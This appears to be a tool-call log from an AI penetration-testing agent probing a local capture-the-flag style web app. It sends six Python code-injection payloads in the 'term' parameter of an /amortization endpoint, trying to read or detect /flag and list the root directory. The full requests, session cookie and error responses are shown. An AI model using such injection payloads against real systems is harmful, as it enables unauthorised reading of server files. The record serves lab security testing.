# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MpPTFagl7Xo4kVChaGs18ySsZC
- **Identifier**: bool_oracle_probe

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: true
headers:
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y
https: auto
max-body-size: 100
max-requests: 6
method: GET
packet: "GET /amortization?term={{params(expr)}} HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n"
query: {}
redirect-times: 3
runtime_id: 326d78c4-b98f-40f4-a763-4dcab48a57e7
timeout: 10
variables:
    expr:
        - 1 if 2%3E1 else 0
        - 1 if open(%27/flag%27).read() else 0
        - 1 if len(open(%27/flag%27).read())%3E0 else 0
        - len(open(%27/flag%27).read())
        - 1 if %27flag%27 in __import__(%27os%27).listdir(%27/%27) else 0
        - 1 if open(%27/flag%27) else 0
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 342,
      "duration_ms": 5,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=1 if 2%3E1 else 0",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=1 if 2%3E1 else 0 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 147,
      "request_truncated": false,
      "response": "HTTP/1.1 400 Bad Request\r\nDate: Mon, 30 Nov 2026 13:15:45 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 342\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 4.01//EN\" \"http://www.w3.org/TR/html4/strict.dtd\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eYour browser sent a request that this server could not understand.\u003cbr /\u003e\n\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.67 (Debian) Server at 172.23.0.3 Port 80\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1236070361.txt",
      "response_preview": "HTTP/1.1 400 Bad Request\r\nDate: Mon, 30 Nov 2026 13:15:45 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nConne",
      "response_received": true,
      "response_size": 524,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=1 if 2%3E1 else 0"
    },
    {
      "artifact_error": null,
      "body_size": 342,
      "duration_ms": 10,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=1 if open(%27/flag%27).read() else 0",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=1 if open(%27/flag%27).read() else 0 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 166,
      "request_truncated": false,
      "response": "HTTP/1.1 400 Bad Request\r\nDate: Mon, 30 Nov 2026 13:15:45 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 342\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 4.01//EN\" \"http://www.w3.org/TR/html4/strict.dtd\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eYour browser sent a request that this server could not understand.\u003cbr /\u003e\n\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.67 (Debian) Server at 172.23.0.3 Port 80\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2192053080.txt",
      "response_preview": "HTTP/1.1 400 Bad Request\r\nDate: Mon, 30 Nov 2026 13:15:45 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nConne",
      "response_received": true,
      "response_size": 524,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=1 if open(%27/flag%27).read() else 0"
    },
    {
      "artifact_error": null,
      "body_size": 342,
      "duration_ms": 14,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=1 if len(open(%27/flag%27).read())%3E0 else 0",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=1 if len(open(%27/flag%27).read())%3E0 else 0 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 175,
      "request_truncated": false,
      "response": "HTTP/1.1 400 Bad Request\r\nDate: Mon, 30 Nov 2026 13:15:45 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 342\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 4.01//EN\" \"http://www.w3.org/TR/html4/strict.dtd\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eYour browser sent a request that this server could not understand.\u003cbr /\u003e\n\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.67 (Debian) Server at 172.23.0.3 Port 80\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2824410511.txt",
      "response_preview": "HTTP/1.1 400 Bad Request\r\nDate: Mon, 30 Nov 2026 13:15:45 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nConne",
      "response_received": true,
      "response_size": 524,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=1 if len(open(%27/flag%27).read())%3E0 else 0"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 24,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=len(open(%27/flag%27).read())",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=len(open(%27/flag%27).read()) HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 159,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:15:45 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3416882439.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:15:45 GMT\r\nServer: Apache/2.4.67 (Debi",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=len(open(%27/flag%27).read())"
    },
    {
      "artifact_error": null,
      "body_size": 342,
      "duration_ms": 16,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=1 if %27flag%27 in __import__(%27os%27).listdir(%27/%27) else 0",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=1 if %27flag%27 in __import__(%27os%27).listdir(%27/%27) else 0 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 193,
      "request_truncated": false,
      "response": "HTTP/1.1 400 Bad Request\r\nDate: Mon, 30 Nov 2026 13:15:45 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 342\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 4.01//EN\" \"http://www.w3.org/TR/html4/strict.dtd\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eYour browser sent a request that this server could not understand.\u003cbr /\u003e\n\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.67 (Debian) Server at 172.23.0.3 Port 80\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-471064034.txt",
      "response_preview": "HTTP/1.1 400 Bad Request\r\nDate: Mon, 30 Nov 2026 13:15:45 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nConne",
      "response_received": true,
      "response_size": 524,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=1 if %27flag%27 in __import__(%27os%27).listdir(%27/%27) else 0"
    },
    {
      "artifact_error": null,
      "body_size": 342,
      "duration_ms": 22,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=1 if open(%27/flag%27) else 0",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=1 if open(%27/flag%27) else 0 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 159,
      "request_truncated": false,
      "response": "HTTP/1.1 400 Bad Request\r\nDate: Mon, 30 Nov 2026 13:15:45 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 342\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 4.01//EN\" \"http://www.w3.org/TR/html4/strict.dtd\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eYour browser sent a request that this server could not understand.\u003cbr /\u003e\n\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.67 (Debian) Server at 172.23.0.3 Port 80\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-352202517.txt",
      "response_preview": "HTTP/1.1 400 Bad Request\r\nDate: Mon, 30 Nov 2026 13:15:45 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nConne",
      "response_received": true,
      "response_size": 524,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=1 if open(%27/flag%27) else 0"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2793566698.txt",
  "request_completed_count": 6,
  "request_count": 6,
  "request_sent_count": 6,
  "response_received_count": 6,
  "status_code_distribution": {
    "400": 5,
    "500": 1
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 6 requests, concurrent=5 ===
[info] [1/6] http://127.0.0.1:32821/amortization?term=1 if 2%3E1 else 0 -> status=400, body=342 bytes, duration=5ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/6] http://127.0.0.1:32821/amortization?term=1 if open(%27/flag%27).read() else 0 -> status=400, body=342 bytes, duration=10ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/6] http://127.0.0.1:32821/amortization?term=1 if len(open(%27/flag%27).read())%3E0 else 0 -> status=400, body=342 bytes, duration=14ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/6] http://127.0.0.1:32821/amortization?term=1 if %27flag%27 in __import__(%27os%27).listdir(%27/%27) else 0 -> status=400, body=342 bytes, duration=16ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/6] http://127.0.0.1:32821/amortization?term=len(open(%27/flag%27).read()) -> status=500, body=265 bytes, duration=24ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/6] http://127.0.0.1:32821/amortization?term=1 if open(%27/flag%27) else 0 -> status=400, body=342 bytes, duration=22ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2793566698.txt
[info] === Batch Request Summary ===
Total: 6, Sent: 6, Responses: 6, Filtered: 0, Transport errors: 0
Status distribution: map[400:5 500:1]

--- Request #1 ---
URL: http://127.0.0.1:32821/amortization?term=1 if 2%3E1 else 0
Path: /amortization?term=1 if 2%3E1 else 0
HTTPS: false
Status: 400
Size: 342 bytes
Duration: 5ms
request #1 packet (preview):
GET /amortization?term=1 if 2%3E1 else 0 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1236070361.txt
Response (truncated):
HTTP/1.1 400 Bad Request
Date: Mon, 30 Nov 2026 13:15:45 GMT
Server: Apache/2.4.67 (Debian)
Conne

--- Request #2 ---
URL: http://127.0.0.1:32821/amortization?term=1 if open(%27/flag%27).read() else 0
Path: /amortization?term=1 if open(%27/flag%27).read() else 0
HTTPS: false
Status: 400
Size: 342 bytes
Duration: 10ms
request #2 packet (preview):
GET /amortization?term=1 if open(%27/flag%27).read() else 0 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2192053080.txt
Response (truncated):
HTTP/1.1 400 Bad Request
Date: Mon, 30 Nov 2026 13:15:45 GMT
Server: Apache/2.4.67 (Debian)
Conne

--- Request #3 ---
URL: http://127.0.0.1:32821/amortization?term=1 if len(open(%27/flag%27).read())%3E0 else 0
Path: /amortization?term=1 if len(open(%27/flag%27).read())%3E0 else 0
HTTPS: false
Status: 400
Size: 342 bytes
Duration: 14ms
request #3 packet (preview):
GET /amortization?term=1 if len(open(%27/flag%27).read())%3E0 else 0 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2824410511.txt
Response (truncated):
HTTP/1.1 400 Bad Request
Date: Mon, 30 Nov 2026 13:15:45 GMT
Server: Apache/2.4.67 (Debian)
Conne

--- Request #4 ---
URL: http://127.0.0.1:32821/amortization?term=len(open(%27/flag%27).read())
Path: /amortization?term=len(open(%27/flag%27).read())
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 24ms
request #4 packet (preview):
GET /amortization?term=len(open(%27/flag%27).read()) HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3416882439.txt
Response (truncated):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Mon, 30 Nov 2026 13:15:45 GMT
Server: Apache/2.4.67 (Debi

--- Request #5 ---
URL: http://127.0.0.1:32821/amortization?term=1 if %27flag%27 in __import__(%27os%27).listdir(%27/%27) else 0
Path: /amortization?term=1 if %27flag%27 in __import__(%27os%27).listdir(%27/%27) else 0
HTTPS: false
Status: 400
Size: 342 bytes
Duration: 16ms
request #5 packet (preview):
GET /amortization?term=1 if %27flag%27 in __import__(%27os%27).listdir(%27/%27) else 0 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-471064034.txt
Response (truncated):
HTTP/1.1 400 Bad Request
Date: Mon, 30 Nov 2026 13:15:45 GMT
Server: Apache/2.4.67 (Debian)
Conne

--- Request #6 ---
URL: http://127.0.0.1:32821/amortization?term=1 if open(%27/flag%27) else 0
Path: /amortization?term=1 if open(%27/flag%27) else 0
HTTPS: false
Status: 400
Size: 342 bytes
Duration: 22ms
request #6 packet (preview):
GET /amortization?term=1 if open(%27/flag%27) else 0 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-352202517.txt
Response (truncated):
HTTP/1.1 400 Bad Request
Date: Mon, 30 Nov 2026 13:15:45 GMT
Server: Apache/2.4.67 (Debian)
Conne

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /amortization?term=1 if 2%3E1 else 0 | 400 | 342 | 5ms | 
2 | /amortization?term=1 if open(%27/flag%27).read() else 0 | 400 | 342 | 10ms | 
3 | /amortization?term=1 if len(open(%27/flag%27).read())%3E0 else 0 | 400 | 342 | 14ms | 
4 | /amortization?term=len(open(%27/flag%27).read()) | 500 | 265 | 24ms | 
5 | /amortization?term=1 if %27flag%27 in __import__(%27os%27).listdir(%27/%27) else 0 | 400 | 342 | 16ms | 
6 | /amortization?term=1 if open(%27/flag%27) else 0 | 400 | 342 | 22ms | 

[info] multi-packet summary: requests=6, sent=6, responses=6, filtered=0, errors=0, status=map[400:5 500:1]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/15_do_http_request_bool_oracle_probe/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/15_do_http_request_bool_oracle_probe/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/15_do_http_request_bool_oracle_probe/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/15_do_http_request_bool_oracle_probe/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/15_do_http_request_bool_oracle_probe/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/15_do_http_request_bool_oracle_probe/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/15_do_http_request_bool_oracle_probe/manifest.json)
